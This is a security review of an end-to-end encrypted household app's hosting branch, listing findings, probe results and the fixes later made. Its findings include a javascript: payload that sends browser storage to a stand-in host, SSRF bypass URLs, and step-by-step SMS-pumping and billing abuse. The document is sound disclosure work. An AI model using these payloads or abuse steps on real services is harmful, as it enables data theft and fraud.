# Housewright Phase 11 hosting and extras: independent security review

Branch `phase-11-hosting`, worktree `/home/hoid/Desktop/hw-hosting`, HEAD `c70ba8c`. Reviewed 2026-11-28.

**Scope.** Commits `54e491f..HEAD` (4 commits, 74 files):

- `crates/server/src/hosted/*`: accounts, plans, extras, archive, providers, webpush, config
- the hosted changes to `handlers.rs`, `links.rs`, `lib.rs`, `limit.rs`, `main.rs`
- `crates/server/hosted-pages/*`
- `crates/crypto/src/page.rs`, `crates/sync/src/hosting.rs`, `crates/api/src/hosting.rs`
- the app screens: Hosting, Extras, Today banner, LabelReader, `sw.js`, `push.ts`, `links.ts` (as now used)
- `deploy/hosted/*`
- `docs/SECURITY.md` (hosted section), D-195..D-220, `docs/GO-LIVE.md`, `docs/legal/*`

**Method.** I read the code first, then checked the documents against it. Nothing in the worktree was changed except this file.

Tests run, all passing:

- `cargo test -p housewright-sync --test hosted` (13)
- `cargo test -p housewright-server --lib hosted` (11; includes the RFC 8291 Appendix A vector)
- `cargo test -p housewright-crypto --lib page` (4)

Scratch programs (session scratchpad `p11/`, build folders removed afterwards):

- `p11/uri`: how `http::Uri` 1.5.0 (the parser ureq uses) reads the endpoints in M1.
- `p11/probe/tests/probe.rs`: seven probes against the real hosted router, using the repository's own test harness (`crates/sync/tests/common`) included by path. The results are quoted in the findings below.

## Verdict for the owner (plain language)

**Ship after fixes.**

The core promise holds. A hosted household's records stay end-to-end encrypted. Nothing in hosting gives the operator a key. The parts a business needs live in a separate `accounts.db`, joined to the encrypted space only by an opaque reference. I could not make one household act on another.

The craft is good in the expected places:

- Webhook signatures are checked in constant time, inside a 5-minute window, with idempotent event ids.
- Sign-in secrets are random and stored only as hashes.
- Deletion really overwrites rows (`secure_delete` plus a WAL checkpoint).
- The Web Push encryption matches the RFC test vector.
- Self-hosted servers do not get the hosted routes.

But hosting is where money and strangers come in, and that is where the gaps are:

1. **A malicious or broken-into hosting server can run code inside the web app** (H1). The web app opens any address the server returns, including `javascript:` ones. That defeats the end-to-end promise for web users.
2. **Free trials cost real money, and there is no ceiling** (H2). Anyone can make unlimited trials with new e-mail addresses. Each trial can send texts to any "+1" number, including Caribbean ones that SMS-fraud rings use, and can buy Opus label readings.
3. **Medium problems:**
   - The push "only to push services" check can be tricked (M1).
   - A cheap or unrelated Paddle product unlocks the full plan (M2).
   - The service can be used to e-mail strangers (M3).
   - The sign-in e-mail prints the comparison number, which defeats the comparison (M4).
   - A handful of addresses can stop everyone from signing in or signing up (M5).

None of these needs a redesign. Each fix is a few lines, listed below.

---

## High

### H1. The web app executes `javascript:` URLs supplied by the hosting server

**Where:**

- `app/src/lib/links.ts:38-42`: `openExternal` falls back to `location.href = href` for any non-http(s) value.
- It is fed server-controlled strings at:
  - `app/src/screens/Hosting.svelte:114-118`: portal and download URL
  - `Hosting.svelte:122-125`: checkout URL
  - `Hosting.svelte:330`: `privacy_url` and `terms_url` from `/v1/health`
- None are validated:
  - `crates/sync/src/hosting.rs:155,174` (`OpenUrl.url`)
  - `crates/api/src/hosting.rs:796,810,829`
  - `HostingInfo.privacy_url` / `terms_url`

**What is wrong.** Phase 11 is the first time the app hands a URL chosen by the server to `openExternal`. On the web build the function does `location.href = href` for anything that is not http(s). The web app has no CSP; `app/index.html` has none, and the Tauri CSP applies only to Tauri.

**Attack.** The adversary is the hosting operator, or anyone who compromises the server. This is the party E2E encryption is meant to defend against: "Neither can anyone who breaks into our server" (privacy policy).

1. The server answers `/v1/account/portal` (or `/v1/health`'s `privacy_url`) with `javascript:fetch('https://x/'+btoa(JSON.stringify(localStorage)))...`.
2. The person clicks "Manage billing", "Privacy", or "The server's encrypted copy".
3. Script runs in the web app's origin. That origin holds the household database, the device keys and the hosting session.

**Status.** Confirmed by code reading: the data flow from server to `location.href` has no check on any path. Not executed in a browser. Assigning a `javascript:` URL to `location.href` runs it in the current document when no CSP forbids it. The Android plugin (`RemindersPlugin.kt:161`) does allow-list `https`, `http`, `tel` and `mailto`. The web path does not.

**Fix.**

1. In `openExternal`, accept only `https:` (and `http:` for loopback in dev) and `mailto:`/`tel:` parsed with `new URL()`. Never assign `location.href` to anything else.
2. In `crates/sync/src/hosting.rs`, refuse an `OpenUrl` or `HostingInfo` URL that is not `https://`.
3. Consider a CSP meta tag for the web build (`script-src 'self'`). It would have blocked this whole class.

## H2. Free trials are unlimited and each one can spend real money; nothing caps total spend

**Where:**

- `accounts.rs:61-77`: `normal_email` keeps `+tags` and dots, so one mailbox has endless addresses.
- `accounts.rs:456-464`: one trial per *account*.
- `extras.rs:267-272`: `phone_ok` accepts any NANP number.
- `extras.rs:371-399`: verification texts spend the trial's allowance.
- `extras.rs:642-665`: label reads.
- `hosted.example.toml`: `trial_texts = 10`, `trial_labels = 5`, model `claude-opus-5-5`.
- `docs/GO-LIVE.md`: no Twilio geo-permission, SMS-pumping or provider spend-limit step.

**What is wrong.**

- A trial costs only a confirmed e-mail; a catch-all domain makes confirming scriptable.
- Each trial gets 10 texts and 5 AI label readings of up to 5 MB.
- `phone_ok` checks only `+1` and that the next digit is not 0 or 1. So it accepts Jamaica (+1-876), the Dominican Republic (+1-809), the BVI (+1-284) and the other Caribbean NANP countries. Those are the classic SMS-pumping (artificial traffic) destinations. Canada is accepted too, although the message says "US mobile numbers".
- The only service-wide brake is the global sign-in bucket of 20 a minute.
- The daily totals are about 28,800 trials, 288,000 texts and 144,000 Opus vision calls. There is no code-level spend ceiling and no circuit breaker.

**Attack.** An SMS-pumping ring runs the open-source client:

1. It signs up `bot+N@catchall.example` in a loop.
2. It creates a household.
3. It switches on texts.
4. It adds Caribbean premium-rate numbers it gets a share of; every "add" sends a code text.

The bill arrives at Twilio. Label-reading abuse is the same, with Anthropic as the payee.

**Status.**

- Confirmed: probe `p4` added `+18765550123`, `+18095550123` and `+12845550123`, and the fake SMS outbox shows a code text sent to each.
- Trial repetition is confirmed by code: a new address means a new account and a new trial, with no other check.
- The cost figures are arithmetic from the configured limits.

**Fix.**

- Restrict texts to US area codes. Use an allow-list of NPA codes, or at least deny the non-US NANP NPAs.
- Set Twilio Messaging geo-permissions to US only, and add that to GO-LIVE.
- No texts and no AI label reading in the trial, or both only after the first payment.
- A service-wide daily ceiling for texts and labels that trips to "fall back" (the D-200 behaviour already exists).
- Spend limits and alerts at Twilio and Anthropic, in GO-LIVE.
- Optional: strip `+tag` for the trial check, or limit trials per e-mail domain.

## Medium

### M1. The push-service allow-list can be bypassed with `?` or `#` (SSRF to any HTTPS host)

**Where:**

- `extras.rs:274-283` (`push_ok`): takes the host as everything before the first `/`.
- `config.rs:232-241` (`host_allowed`): `*.notify.windows.com` is matched with `ends_with`.
- `webpush.rs:83-90` (`url_origin`): the same split.
- `providers.rs:852`: the POST goes to the raw endpoint string.

**What is wrong.** `https://evil.example?.notify.windows.com/x` has no `/` before `?`. So the "host" is `evil.example?.notify.windows.com`, which ends with `.notify.windows.com` and is allowed. But `http::Uri` (used by ureq) parses the host as `evil.example`. The same works with `#`.

**Attack.** A household device adds a push destination with such an endpoint. The send loop then POSTs, from the server, to any HTTPS host on port 443:

- external hosts, with a VAPID JWT signed by the service;
- internal services that present a valid certificate;
- `169.254.169.254` (blocked only because it is plain HTTP).

The SECURITY.md and D-215 claim that "the sender cannot be pointed at internal addresses" is false.

**Status.** Confirmed.

- `p11/uri` shows `http::Uri` gives host `evil.example` and `127.0.0.1` for these strings.
- Probe `p1`: the server accepted both `https://evil.example?.notify.windows.com/x` and `https://169.254.169.254#.notify.windows.com`. The send loop then dispatched pushes to both.

**Fix.**

- Parse the endpoint with a real URL parser (`http::Uri` or `url`).
- Require scheme `https`, no userinfo, no port, no query and no fragment.
- Match the parsed host against the allow-list.
- Use the same parsed origin for the VAPID `aud`.
- Turn off redirects for the push agent (`max_redirects(0)`).
- Add the two strings above to the test's "bad" list.

### M2. Any Paddle subscription naming the household grants the full paid plan, whatever it is for

**Where:**

- `providers.rs:455-499`: `subscription.*` events never check that the items include the month or year plan price. They count only block prices.
- `providers.rs:462`: `trialing` is mapped to `active`.
- `accounts.rs:718-748`: any `active` status sets the plan to `active`, with quota `paid_gb + blocks`.

**What is wrong.** "Prices are matched by id" holds only for blocks and top-ups. The plan itself is granted by status alone.

**Attack.**

- Paddle checkouts can be opened by Paddle.js with the seller's public client-side token, chosen items and arbitrary `customData`. Using that, a customer can subscribe to the 50 GB block price alone ($2), or any other recurring product on the same Paddle account (the seller also sells hardware), or a Paddle trial. The `custom_data.household` is their own ref. They get the $5 plan with 25 GB plus 50 GB.
- With someone else's ref the same trick attaches the attacker's subscription to that household. Cancelling it then puts the victim's household into read-only and starts the 60-day deletion clock. Refs are 128-bit and not shown to other users, so this half is theoretical unless refs leak (Paddle exports, support tickets).

**Status.**

- The server side is confirmed. Probe `p2` sent a signed `subscription.created` with status `trialing` and only `pri_test_block_month` as its item. The household became `active` with a 75 GB quota.
- The Paddle.js tampering step is from Paddle's documented client-side checkout. It was not tried against Paddle.

**Fix.**

- Grant `active`/`past_due` only if the items contain exactly one of `price_month` or `price_year`. Otherwise ignore the event and log it.
- Treat `trialing` as not paid unless a Paddle trial is deliberately configured.
- Optionally fetch the transaction or subscription from Paddle's API on `subscription.created` to confirm it, instead of trusting `custom_data` alone.

### M3. Confirmation codes let anyone mail (and text) strangers, without bound over time

**Where:**

- `extras.rs:291-433` (`add_destination`): every add e-mails or texts a code to any address or number.
- `limit.rs:55`: `"destination" => (10.0, 1.0)` is 10, then 1 a minute, per address.
- `extras.rs:504-535`: remove-and-re-add resets the 5-per-device and 30-per-household counts.

**What is wrong.** Verification stops strangers from getting *reminders*, but the code message itself goes to any address. There is no per-recipient limit for e-mail codes and no daily cap.

**Attack.**

- From one address: 60 "Housewright reminder code" e-mails an hour to a victim, forever. Many addresses (or IPv6 /64s) multiply that.
- Mass-mailing random addresses produces bounces and complaints. Postmark suspends senders for that, which would stop sign-in e-mails for every customer.
- Texts are capped by the allowance, but see H2.

**Status.** Confirmed: probe `p3` sent 10 code e-mails to `stranger@victim.example` in about 11 s before the bucket refilled at 1 a minute.

**Fix.**

- Limit codes per recipient (hash of the address or number), for example 3 a day, as sign-in already does per mailbox.
- Limit adds per household per day, counting removed ones.
- Keep the code message free of any user-chosen text (it already is).

### M4. The sign-in e-mail contains the number it asks the reader to compare

**Where:** `accounts.rs:145`: "The app is showing the number {match_number}. Only confirm if it matches."

**What is wrong.** The four-digit number is meant to be compared between the page and the device the person is holding. Printing it in the e-mail means the page always "matches" the e-mail. A person who did not start the sign-in sees the number in the e-mail, sees the same number on the page, and confirms.

**Attack.**

1. The attacker starts a sign-in for the victim's address. The attacker's device shows the number, and so does the e-mail.
2. The victim follows the e-mail and clicks "Yes".
3. The attacker's poll receives the session.

With that session the attacker can:

- cancel the plan;
- download the encrypted copy;
- delete the account, which wipes the household's server copy (the confirmation asks only for the e-mail address, which the attacker knows).

SECURITY.md calls the number "a hint"; the e-mail makes it no hint at all.

**Status.** Confirmed: probe `p6` checked that the number returned to the starter is in the e-mail sent to the victim.

**Fix.**

- Remove the number from the e-mail.
- Better: ask on the page for the number shown in the app, as a two-digit or four-digit entry.
- Make "No, this was not me" call a `cancel` route that kills the sign-in. Today it only hides the buttons (`signin.js:56-62`) and the link stays usable.
- Ask for a fresh sign-in (a new link) before account deletion.

### M5. Global and shared rate-limit buckets let a few addresses stop all sign-ins and sign-ups

**Where:**

- `limit.rs:50,69`: `signin` is 5 per address, but only 200 then 20 a minute for the whole service.
- `limit.rs:37,66`: `create` is 20 then 20 an hour for the whole service, and it is spent before the claim is checked (`handlers.rs:187`).
- `limit.rs:14,80-87`: one 10,000-key table with half-eviction is shared by every bucket, including the per-mailbox one.
- `accounts.rs:97`: the per-mailbox bucket allows 3 an hour.

**Attack.**

- With 40 IPv4 addresses (or IPv6 /64s) sending 5 junk sign-ins each, nobody can sign in. The same goes for creating households: `POST /v1/spaces` with an empty body from 4 addresses uses up the hour.
- Three sign-ins an hour for a victim's address lock that victim out of sign-in indefinitely.
- An attacker with a /48 (65k /64s) can create enough limiter keys to evict a victim's mailbox bucket. They can then e-mail-bomb the victim at the global rate.

**Status.**

- Confirmed: probe `p5` sent 45 forwarded addresses × 5 junk starts, and a fresh customer's first sign-in got `429 rate_limited`.
- The `create` and eviction effects are confirmed by code reading.

**Fix.**

- Spend the global `signin` token only after the per-mailbox check passes, and raise it substantially. Rely on the per-mailbox limit for e-mail volume.
- For `create` in hosted mode, check the claim before the rate limit. Rate-limit only failures, as links do with `link-bad`.
- Keep per-mailbox buckets in their own table that is never evicted inside the window (or keep them in `accounts.db`).
- Consider letting an already-signed-in device skip the mailbox limit.

## Low

### L1. The tenant-page gate trusts the server to say whether it is hosted, and fails open

**Where:** `crates/api/src/hosting.rs:391-411` and `448-466`.

**What is wrong.**

- `is_hosted()` decides whether the page check runs by asking the server's `/v1/health` and caching the answer per server.
- A health error returns `false` without caching it, so that one link is made unchecked.
- A server that never declares `hosting` is never checked.

**Attack.** A hosting server that serves a modified `/l/` page makes `/v1/health` fail for the request that comes just before link creation. A device that has not cached "1" yet (a new device) then makes the link without the check.

**Status.** Confirmed by code reading.

**Fix.**

- Treat the build-time hosting address (D-220) and any server that ever reported `hosting` as hosted permanently.
- On a health error, refuse the link (fail closed) rather than skipping the gate.

The check's real reach is limited anyway, as SECURITY.md says. The app's requests are trivially told apart from a tenant's browser (no `Sec-Fetch-*` headers, a different User-Agent), so targeted serving is not detected. Say "detects careless or broad changes" rather than imply more.

### L2. Retention claims do not match the code

**Usage counts.** `usage` rows are deleted only with the household (`plans.rs:387`), so they live as long as the household. SECURITY.md says "about a year"; the privacy policy says "about 13 months".

**Sent reminders and their titles.**

- They are pruned only when the device PUTs that destination's schedule again (`extras.rs:604-609`).
- A device that goes quiet leaves sent titles in place.
- So does a household in read-only, where PUT is refused: they stay until the 60-day deletion.
- SECURITY.md and the privacy policy say "until sent (plus a week)".
- Probe `p7` found a sent title still stored 30 days later.

**Fix.** Prune `sent_ms < now - 7 days` and `month < 13 months ago` in `plans::tick`.

### L3. Billing states that lock deletion or keep charging

**Deletion blocked forever.** `delete_account` refuses to delete if `cancel(sub, true)` fails (`accounts.rs:653-661`). If the local state is stale (`active` while Paddle already ended the subscription, after a lost or out-of-order webhook), Paddle answers an error, so the account can never be deleted.

**Subscriptions the server ignores.**

- Deleting the account while a checkout is still open leaves a subscription naming a deleted ref. `by_ref` returns none, and Paddle keeps billing it.
- So does paying twice from two open checkouts: the second is ignored by the `other_sub` check at `accounts.rs:719-724`.

**Fix.**

- Treat "already cancelled" (or a 4xx on cancel after a `GET /subscriptions/{id}` shows it ended) as success.
- For a subscription event naming an unknown, deleted or already-subscribed ref, cancel it at once through the API, and e-mail support.

### L4. The label allowance can be overspent concurrently

**Where:** `extras.rs:642-665`.

**What is wrong.** `can_spend` is checked and the accounts lock released. The (slow) Claude call runs, then `spend` runs and its `false` result is ignored. Concurrent requests all pass the check, so a household can exceed its cap by however many reads are in flight (10 burst per address, more with more addresses). This is free Opus calls. The signin-code attempt counter has the same read-then-increment shape (`accounts.rs:322-338`), which is harmless given the code's 40 bits.

**Fix.** Reserve the allowance (spend) before calling the provider, and refund it on failure.

### L5. Backups: the keys live on the server, and the backup user can delete them

**Where:** `deploy/hosted/housewright-backup.service`, `backup.env.example`.

**What is wrong.**

- The restic password and the B2 key are on the same machine.
- `forget --prune` needs delete rights.
- So anyone who gets root can read every backup (accounts.db with every e-mail address), and can also destroy them.
- "Encrypted again by us" is true, but the encryption protects only against B2, not against a server compromise.

**Fix.**

- Use a B2 application key without `deleteFiles`, plus B2 Object Lock or lifecycle rules, and run `prune` from a separate machine.
- Alternatively, back up to an append-only `rest-server`.
- Keep the restic password offline as well. GO-LIVE already says this.

### L6. The legal drafts claim more than the code does

**Privacy policy, "Neither can anyone who breaks into our server".** Not true for:

- web-app users (H1);
- tenants on a targeted page (L1);
- extras data, which SECURITY.md already admits.

**"Counts... about 13 months" and "Until it is sent (then a week)".** See L2.

**"Switching it off deletes it" and "deletes ... anything shared with an extra, at once".** True for this server. Postmark and Twilio keep their own message logs, with the recipient and body (titles), for their own retention periods. Say so, and set Postmark's retention to the minimum.

**Backups "at most {{BACKUP_RETENTION_DAYS}} days".** With 7 daily, 4 weekly and 3 monthly, the oldest monthly can be close to 4 months old. Fill in about 120 days, not 90 (D-219 says "about 90").

## Notes (no change needed, or small)

- **N1.**
  - `/a/test-checkout` is served in production too (`mod.rs:263`). It is harmless; serve it only with the fake billing provider.
  - `seller_name` is put into HTML unescaped (`accounts.rs:814-821`). It comes from the operator's config, so this is fine.
- **N2.** The server accepts reminders up to 400 days ahead (`extras.rs:579`). D-214 discloses 60 days, and the app sends 60 (`api/src/hosting.rs:59`). Enforce about 61 days on the server so that disclosure is what the server enforces.
- **N3.** Archive tickets have no rate limit on creation. They live in an in-memory map cleaned once a minute (`archive.rs:41-65`), and devices are signed, so this is low risk. Add the `archive` limit to `ticket` too.
- **N4.** `import-archive` is not transactional and reads each JSONL member into memory whole. It is an operator CLI on the operator's own file, so this is acceptable. Wrap it in one transaction so a failed import leaves nothing behind. Path traversal is correctly prevented (`name_ok` plus `blob_copy_path` with parsed ids; non-regular entries are refused).
- **N5.** Release rollback: once `TRUSTED_RELEASE_KEYS` is non-empty, any old signed release is accepted forever. Add a minimum version or an expiry to the signed manifest when the key is made. With the key list empty, as now, the check fails closed (exact match only). That is correct, but every page change needs app and server shipped together.
- **N6.** `signout` removes only the current session, and there is no "sign out everywhere". Sessions last 90 days. Account deletion does remove them all.
- **N7.** The snapshot directory is created by root with the default umask (`lib.rs` `snapshot`, backup unit), so `accounts.db` copies are world-readable on the host while a backup runs. Set `UMask=0077` in `housewright-backup.service`.
- **N8.** In read-only, invitations, joins and roster changes still work, and tenants can still submit to existing links (bounded by the link quota). SECURITY.md lists most of this. Say "adding devices" too, if that is intended.
- **N9.** The Claude request's `anthropic-version: 2026-10-21`, the `anthropic-beta` header and the `fallbacks`/`output_config` fields could not be checked here (no real calls were made). Check them against the API docs before go-live. A wrong value fails closed ("label couldn't be read"), not open.

## SECURITY.md claims checked and found true

- Hosted mode is opt-in. Without `--hosted` no hosted route exists and `accounts.db` is not created (`lib.rs` router merge; test `a_self_hosted_server_has_no_hosting`).
- `accounts.db` is separate. It is joined to the encrypted space only by `households.space`. The lock order is as stated.
- `secure_delete = ON` is set on both databases in hosted mode, and deletion ends with `wal_checkpoint(TRUNCATE)`. `purge_space` covers every space-keyed table in the main database (checked against every `CREATE TABLE`) and removes `blobs/<space>/`.
- Creating a household uses a one-time claim: 24 random bytes, SHA-256 stored, bound atomically with `UPDATE ... WHERE claim_hash = ? AND space IS NULL`, and undone if creation fails.
- Sign-in:
  - Every response has the same shape, and an e-mail is sent in every case.
  - No account row exists before confirmation.
  - Poll secret, token and code are stored hashed.
  - Confirm clears the token, and poll hands out the session once.
  - Codes are compared in constant time, five tries per sign-in.
  - Sessions are 32 random bytes, Bearer only (so no CSRF surface), hashed, 90 days.
  - I found no enumeration through responses or timing. The only per-account branch is the e-mail wording, which only the mailbox owner sees.
- Webhooks:
  - HMAC-SHA256 over `ts:body`, checked with `verify_slice` (constant time), with several `h1` accepted.
  - A ±5-minute window.
  - Event ids are inserted in the same transaction (idempotent).
  - Older subscription events are ignored.
  - An event for a household with a different active subscription is ignored.
  - Block and top-up prices are matched by id. (The plan price is not; see M2.)
- Read-only: `write_check` guards pushes, file uploads, link creation, link updates and replies, and quotas come from the plan inside the existing atomic check.
- Deletion: `purge_space` and `delete_household` remove rows, files, extras, usage and top-ups. Account deletion cancels billing first and removes sessions, sign-ins and the account.
- Extras:
  - Every request type has `deny_unknown_fields`.
  - The disclosure version must match.
  - Destinations are bound to household and device; another household's id answers 404.
  - E-mail and text destinations need a six-digit code (hashed, 15 minutes, five tries) before reminders flow.
  - Titles are refused without `include_title`, and cleaned (no control characters, one line, 120 characters).
  - The send loop skips non-running households and extras that are off, drops reminders more than 6 hours late, and retries three times.
- Push:
  - RFC 8291 `aes128gcm` with a fresh P-256 key and salt per message, verified against Appendix A.
  - Contentless pushes have an empty body.
  - VAPID is ES256, 12-hour expiry, with the key file at 0600 (and `UMask=0077` in the unit).
  - The allow-list claim is false; see M1.
- AI label reading:
  - At most 5 MB decoded, JPEG/PNG/WebP only.
  - A fixed system text, one image and "Read this label." (test `claude_request_carries_one_image_and_nothing_else`).
  - Schema-constrained and clipped output.
  - The photo is neither stored nor logged (errors log only the status).
  - Prompt injection can at worst produce a wrong draft that the person reviews.
  - Counted only after success. (The concurrency gap is L4.)
- Caps: no code path charges money. Past the cap, texts fall back and labels refuse calmly.
- Archive: a 32-byte one-time ticket, hashed, 10 minutes; `import-archive` checks every name before writing a file.
- Tenant page release:
  - The digest is a length-prefixed transcript of the CSP and the path and hash pairs.
  - The Ed25519 signature is domain-separated, and the key must be in `TRUSTED_RELEASE_KEYS`.
  - The client fetches the four files plus `release.json` and requires the same CSP header on all of them.
  - The server refuses to start with a signed release that does not match its own page.
- Deploy:
  - Secrets are systemd credentials, not environment variables.
  - The service binds to 127.0.0.1 behind Caddy (TLS, HSTS).
  - nftables allows only SSH from the admin address, plus 80 and 443.
  - The Caddy log drops the URI, headers and client IP, so archive tickets in the path are not logged.
  - `behind_proxy` takes the last `X-Forwarded-For` entry.

---

## Fixes (2026-11-28, branch `phase-11-hosting`)

Every finding is fixed. Each has a regression test. The decisions are D-221 to D-228 in `docs/DECISIONS.md`, and `docs/SECURITY.md` is corrected to match. Tests named without a path are in `crates/sync/tests/hosted.rs`.

### H1. Server-supplied URLs

**Fix.**

- `openExternal` opens only `https:`, `mailto:`, `tel:`, and `http:` to loopback. The check is `safeHref`, which uses `new URL()` (`app/src/lib/links.ts`); `location.href` is never set to anything else.
- `crates/sync/src/hosting.rs`, `check_open_url`: every URL the server hands over (checkout, portal, archive ticket) must be the hosting server's own origin, or `https://` on Paddle's checkout and portal hosts. More hosts can be added at build time with `HW_OPEN_HOSTS`.
- User info and IP literals are refused.
- The privacy and terms URLs from `/v1/health` get the same check. A bad one is dropped (`crates/api/src/hosting.rs`, `hosting_info`).
- The web build gets a strict CSP meta tag (`app/vite.config.ts`, `webCsp`): `script-src 'self' 'wasm-unsafe-eval'`, `object-src 'none'`, `base-uri 'none'`, `form-action 'none'`.
- The Tauri CSP gains `script-src 'self'`, `object-src 'none'`, `base-uri 'none'` and `form-action 'none'`.

**Tests.**

- `hosting::tests::only_safe_addresses_are_opened` (sync)
- `app/src/lib/safe-href.test.ts`
- The full Playwright suite passes under the web CSP.

### H2. Trials, phone numbers and service-wide spend

**Fix.**

- Texts and AI label reading need a paid plan (D-221). Trial allowances are now 0, and `extra_on`, SMS destinations and label reads refuse during the trial (`paid_plan_needed`).
- US area codes only, from an allow-list for the 50 states and DC (`crates/server/src/hosted/nanp.rs`). It is checked against the Canadian, Caribbean, territory and non-geographic codes.
- Service-wide daily ceilings `[limits] daily_texts` and `daily_labels`. They are reserved atomically with the household allowance; when reached, the extras fall back calmly (`labels_busy`).
- GO-LIVE now covers Twilio's US-only geo-permissions, SMS-pumping protection, Twilio and Anthropic spend limits and alerts, and the model costs for Q-44.

**Tests.**

- `caps_fall_back_never_bill_and_top_ups_count`: the trial refusal, plus Jamaica, the Dominican Republic, the BVI, Toronto, premium and UK numbers refused with no code sent.
- `the_service_wide_daily_ceiling_falls_back_calmly`
- `nanp::tests`

### M1. Push endpoint parsing

**Fix.**

- `PushConfig::endpoint_ok` parses with the `url` crate.
- It requires `https`, a domain host (no IP literal), no user info, no port and no fragment.
- The host must match the allow-list exactly, or a `*.` suffix on a label boundary.
- A query is allowed: Microsoft's endpoints carry `?token=`, and the parsed host decides.
- It is checked at add time and again at send time, and the parsed URL is what gets requested.
- VAPID `aud` uses the parsed origin.
- The push agent follows no redirects.

**Tests.**

- `config::tests::the_example_settings_file_is_valid`: the review's strings and more.
- `push_endpoints_cannot_smuggle_another_host`

### M2. What a Paddle event grants

**Fix.**

- Checkouts are created by the server, which records each transaction id in `checkouts`.
- A subscription event is applied to the household that already holds it, else to the household whose checkout created it. Custom data that conflicts is flagged and ignored.
- The plan is granted only when the items hold exactly one of the configured month or year prices.
- Storage blocks count only from the block price for the same billing period.
- Top-ups apply only to a top-up checkout the server made.
- A Paddle `trialing` subscription is never treated as paid.
- Anything unexpected is written to `billing_flags` (D-223).

**Tests.**

- `only_the_plan_price_from_our_own_checkout_grants_the_plan`
- `webhooks_refuse_forgery_and_replay_and_apply_once_in_order`: a top-up for a foreign transaction is ignored.
- `providers::tests::paddle_events`

### M3. Confirmation codes

**Fix.** Daily counters in `accounts.db` (D-224):

- per recipient, keyed by a hash of the address: 3 a day;
- per household: 10 adds a day, with removed addresses counted;
- service-wide: `daily_code_mail` code e-mails.

Removing and re-adding does not reset them.

**Test.** `codes_to_one_address_are_limited_even_after_remove_and_re_add`

### M4. The sign-in number

**Fix.**

- The e-mail no longer contains the number.
- The page asks for the number shown on the device that asked; `/signin/look` reveals nothing.
- Three wrong numbers, or "This was not me" (`/signin/cancel`), kill the link and the code (D-225).
- The design is documented in SECURITY.md.

**Tests.**

- `magic_links_are_single_use_expire_and_do_not_enumerate`
- `a_sign_in_can_be_refused_from_the_e_mail`
- The Playwright sign-in step

### M5. Rate limits

**Fix.**

- The service-wide sign-in ceiling is removed. Sign-in polls and links have none either.
- Per-address limits remain, with IPv6 counted per /64.
- The per-mailbox limit counts unused, unexpired links in `accounts.db`. It cannot be evicted, and a used or expired link frees a slot.
- Hosted household creation checks the claim first and spends the `create-bad` budget only on a wrong claim.

**Test.** `many_addresses_cannot_lock_everyone_out_of_signing_in`: 60 addresses × 5 junk starts, and a new customer still gets in.

### L1. Tenant-page check

**Fix.**

- "Hosted" is sticky once seen, and is also true for the build-time hosting address.
- The page check runs before every link on every server.
- On a hosted server, or one that cannot be asked, a page that differs or cannot be fetched means no link (`page_unchecked`).
- SECURITY.md now says the check "detects careless or broad changes".

**Test.** `crates/api/tests/hosting.rs`: with `/l/` and `/v1/health` unreachable, `create_report_link` fails with `page_unchecked`.

### L2. Retention

**Fix.** `plans::tick` prunes:

- sent reminders after 7 days;
- `usage` after 13 months;
- daily counters after 2 days.

The documents now say 13 months.

**Test.** `shared_reminders_follow_the_documented_retention_and_horizon`: the title is gone from the database file after 8 days, with no device activity.

### L3. Stale billing state

**Fix.**

- If cancel fails, the server asks Paddle for the subscription's status (`Billing::subscription_status`).
- If it has already ended, cancel lapses the plan locally and delete proceeds.
- A second subscription for a paid household is cancelled immediately and flagged.
- So is one for a deleted account's checkout.

**Tests.**

- `cancel_and_delete_work_when_the_local_state_is_stale`
- `only_the_plan_price_from_our_own_checkout_grants_the_plan`

### L4. Allowance reservation

**Fix.** The label allowance and the service ceiling are reserved inside the accounts lock before the Claude call, and refunded if it fails. The same applies to SMS codes and reminders.

**Test.** `the_service_wide_daily_ceiling_falls_back_calmly`, plus the caps test. The concurrency itself is shown by the code: reserve before the call.

### L5. Backups

**Fix.**

- The backup unit no longer runs `forget`/`prune`.
- The server's B2 key has no `deleteFiles`.
- Object Lock or a versions lifecycle rule is enabled on the bucket.
- Pruning runs monthly from the owner's machine with a separate key, documented in GO-LIVE.
- The restic password and the pruning key are listed as offline secrets.

**Test.** None in code: these are deployment files.

### L6. Legal drafts

**Fix.**

- The privacy draft no longer says "anyone who breaks in" without qualification.
- Retention is 13 months for usage counts and about 120 days for backups.
- It says Postmark's and Twilio's own message logs exist, and how long they keep them (placeholders).
- It says texts and AI label reading are paid-only.
- The terms describe the daily limits.

**Test.** None: these are documents.

### Notes

- **N1.** `/a/test-checkout` is served only with the fake billing provider. Test: `the_test_checkout_page_is_only_for_the_test_provider`.
- **N2.** The server accepts reminders at most 61 days ahead. Test: `shared_reminders_follow_the_documented_retention_and_horizon`.
- **N3.** Archive ticket creation is rate-limited.
- **N4.** A failed `import-archive` purges what it wrote.
- **N5.** Signed releases carry a monotonic number, which is part of the signed message. An app refuses a signed release that is not newer than its own `PAGE_RELEASE`, or older than the newest it has accepted (stored per device). A test fails when the page changes without the number moving. Test: `page::tests`.
- **N6, N8, N9.** Documented in SECURITY.md ("After the Phase 11 review").
- **N7.** `UMask=0077` on the backup unit.

**Also done.** The label-reading model is the `[claude] model` setting. The default is still `claude-opus-5-5`; Q-44 stays with the owner, and GO-LIVE shows the costs of both models.
